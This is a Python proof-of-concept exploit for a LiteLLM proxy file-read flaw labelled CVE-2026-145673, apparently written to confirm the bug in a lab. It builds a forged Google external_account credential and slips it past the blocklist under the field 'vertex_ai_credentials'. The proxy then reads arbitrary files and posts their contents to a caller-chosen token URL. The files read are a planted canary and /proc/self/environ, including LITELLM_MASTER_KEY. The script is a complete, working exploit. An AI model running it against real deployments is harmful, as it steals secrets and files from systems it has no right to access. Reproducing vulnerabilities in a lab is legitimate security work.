#!/usr/bin/env python3
"""CVE-2026-145673 -- LiteLLM /utils/transform_request file read via Vertex credentials.

The proxy's request-body blocklist contains "vertex_credentials" but not
"vertex_ai_credentials". The Vertex transformer reads both spellings
(main.py:3504-3506), so the unlisted one reaches the same code.

A Google `external_account` credential carries `credential_source.file`. The
google-auth library opens that path and sends its contents to the credential's
`token_url` as the OAuth subject token. The caller chooses both the path and the
URL, so the file goes wherever the caller points.

This PoC drives that from outside the target and reads the answer back from the
sink -- an HTTP server the lab runs inside the target container. The file's
contents arriving at the sink IS the verdict. It is not inferred from the
proxy's error message, which only says the token exchange failed.

Two files are read in one run so the claim is "arbitrary file read" rather than
"one hard-coded path worked": a canary file, and /proc/self/environ.

Exit: 0 reproduced, 1 not vulnerable, 2 inconclusive.
"""

import argparse
import json
import sys
import urllib.error
import urllib.request

CVE = "CVE-2026-145673"

REPRODUCED = 0
NOT_VULNERABLE = 1
INCONCLUSIVE = 2

VERDICT_CODES = {"reproduced": REPRODUCED,
                 "not_vulnerable": NOT_VULNERABLE,
                 "inconclusive": INCONCLUSIVE}

CANARY = "FILE-READ-CANARY-4b7e1"


def readback(sink_url, timeout):
    """List the requests the sink has received.

    The sink exposes its recordings through a directory the PoC cannot read
    directly, so the lab mounts them as JSON over the same port: GET /captured.
    See exfil_server.py.
    """
    req = urllib.request.Request(sink_url.rstrip("/") + "/captured")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return json.loads(r.read()), None
    except (urllib.error.URLError, TimeoutError, OSError, ValueError) as e:
        return None, "%s: %s" % (type(e).__name__, e)


def attack(proxy_url, master_key, file_path, sink_url, timeout, deliver_url=None,
           param="vertex_ai_credentials"):
    """One transform_request.

    Two URLs, because the target and the PoC see the sink from different
    networks. `sink_url` is how THIS script reads recordings back. `deliver_url`
    is where the proxy must send the credential's subject token, resolved from
    inside the target container -- for a published -P port that is the
    container's own port, not the host port the PoC uses.
    Measured: using the host port here makes the proxy dial a closed port and
    the sink sees nothing, which reads exactly like "not vulnerable".

    `param` exists so the same code can send the control: the identical
    credential under a field name the transformer does not read.
    """
    cred = {
        "type": "external_account",
        "audience": "//iam.googleapis.com/projects/1/locations/global/workloadIdentityPools/p/providers/x",
        "subject_token_type": "urn:ietf:params:oauth:token-type:jwt",
        "token_url": (deliver_url or sink_url).rstrip("/") + "/token",
        "credential_source": {"file": file_path},
    }
    body = {
        "call_type": "completion",
        "request_body": {
            "model": "vertex_ai/gemini-pro",
            "messages": [{"role": "user", "content": "lab"}],
            param: cred,
        },
    }
    req = urllib.request.Request(
        proxy_url.rstrip("/") + "/utils/transform_request",
        data=json.dumps(body).encode(),
        method="POST",
        headers={"Authorization": "Bearer %s" % master_key,
                 "Content-Type": "application/json"},
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), None
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), None
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        return 0, "", "%s: %s" % (type(e).__name__, e)


def run(args):
    rows = []

    def add(check, observed, expected, ok):
        rows.append({"check": check, "observed": observed,
                     "expected": expected, "ok": bool(ok)})

    start, err = readback(args.sink_url, args.timeout)
    if err is not None:
        add("the sink is reachable", err[:100], "a JSON listing", False)
        return rows, "inconclusive"
    before = len(start)
    add("the sink is reachable", "%d request(s) so far" % before, "a JSON listing", True)

    # --- control: the same credential under a field nobody reads ----------
    # The payload goes in `vertex_ai_credentials`, which the transformer reads.
    # The control sends the identical credential under a name it does not read.
    # If the sink stays empty for the control and fills for the payload, the
    # traffic is attributable to the field and not to the lab's harness. Without
    # this row a reader has only this script's word that the sink was idle.
    cstatus, _, cerr = attack(args.url, args.master_key, args.canary_path,
                              args.sink_url, args.timeout, args.deliver_url,
                              param="vertex_credentials_control")
    if cerr is not None:
        add("the control request is answered", cerr[:100], "an HTTP response", False)
        return rows, "inconclusive"
    ccap, _ = readback(args.sink_url, args.timeout)
    control_silent = len(ccap or []) == before
    add("the control field reaches no file read",
        "HTTP %d, %d new request(s)" % (cstatus, len(ccap or []) - before),
        "0 new requests", control_silent)
    if not control_silent:
        # The harness itself is producing sink traffic, so no row below can be
        # attributed to the CVE.
        return rows, "inconclusive"

    # --- file 1: the canary the lab planted -------------------------------
    status, text, terr = attack(args.url, args.master_key, args.canary_path,
                                args.sink_url, args.timeout, args.deliver_url)
    if terr is not None:
        add("the target answers /utils/transform_request", terr[:100],
            "an HTTP response", False)
        return rows, "inconclusive"
    add("the target answers /utils/transform_request", "HTTP %d" % status,
        "any HTTP status", True)
    if status == 401:
        add("the master key authenticates", "HTTP 401", "not 401", False)
        return rows, "inconclusive"

    captured, _ = readback(args.sink_url, args.timeout)
    new = (captured or [])[before:]
    blob = json.dumps(new)
    canary_ok = CANARY in blob
    add("the canary file's contents reach the attacker's URL",
        "found" if canary_ok else "not found in %d new request(s)" % len(new),
        CANARY, canary_ok)

    # --- file 2: /proc/self/environ, what the advisory names --------------
    before2 = len(captured or [])
    attack(args.url, args.master_key, "/proc/self/environ", args.sink_url,
           args.timeout, args.deliver_url)
    captured2, _ = readback(args.sink_url, args.timeout)
    new2 = json.dumps((captured2 or [])[before2:])
    # The environment must show something recognisable. LITELLM_MASTER_KEY is
    # the value the advisory says is exfiltratable; it is a sk- shape and the
    # lab sets it, so its presence proves /proc/self/environ was really read.
    env_ok = "LITELLM_MASTER_KEY" in new2
    add("/proc/self/environ is read the same way",
        "LITELLM_MASTER_KEY present" if env_ok else "not present in %d new request(s)"
        % (len(captured2 or []) - before2),
        "the environment", env_ok)

    if canary_ok and env_ok:
        return rows, "reproduced"
    if canary_ok or env_ok:
        return rows, "inconclusive"
    return rows, "not_vulnerable"


def emit(rows, verdict, args):
    code = VERDICT_CODES[verdict]
    if args.json:
        print(json.dumps({"cve": CVE, "verdict_code": code, "checks": rows}, indent=2))
        return
    print("%s -- LiteLLM file read via /utils/transform_request" % CVE)
    print("target %s   sink %s\n" % (args.url, args.sink_url))
    width = max(len(r["check"]) for r in rows) + 2
    for r in rows:
        print("  %-*s %-46s %-18s %s" % (width, r["check"], r["observed"][:46],
                                          r["expected"][:18], "OK" if r["ok"] else "FAIL"))
    print()
    print("RESULT %d %s" % (code, {0: "REPRODUCED", 1: "NOT_VULNERABLE",
                                   2: "INCONCLUSIVE"}[code]))
    if code == REPRODUCED:
        print()
        print("The proxy read a local file and sent its contents to a URL the")
        print("caller chose. The verdict is the bytes arriving at the sink, not the")
        print("proxy's error message -- that only reports the token exchange failed.")


def main():
    p = argparse.ArgumentParser()
    p.add_argument("-u", "--url", required=True, help="base URL of the proxy")
    p.add_argument("--sink-url", required=True,
                   help="base URL of the lab's token-endpoint sink, reachable from the proxy")
    p.add_argument("--master-key", required=True)
    p.add_argument("--deliver-url", default=None,
                   help="the sink as the TARGET sees it (default: --sink-url). For a "
                        "published -P port pass the container-side address the lab's "
                        "entrypoint binds, not the host port `docker port` reports")
    p.add_argument("--canary-path", default="/tmp/lab-secret.env",
                   help="a file in the target container the lab planted a canary in")
    p.add_argument("--timeout", type=float, default=30.0)
    p.add_argument("--expect", required=True, choices=("vulnerable", "patched"))
    p.add_argument("--json", action="store_true")
    args = p.parse_args()

    rows, verdict = run(args)
    emit(rows, verdict, args)

    # The verdict word becomes an exit code in exactly one place, so the three
    # outcomes cannot drift apart across branches.
    if verdict == "reproduced":
        code = REPRODUCED
    elif verdict == "not_vulnerable":
        code = NOT_VULNERABLE
    else:
        code = INCONCLUSIVE

    expected = REPRODUCED if args.expect == "vulnerable" else NOT_VULNERABLE
    if code != expected:
        print("\nNOTE: --expect %s predicted %d, measured %d." % (args.expect, expected, code))
    return code


if __name__ == "__main__":
    sys.exit(main())
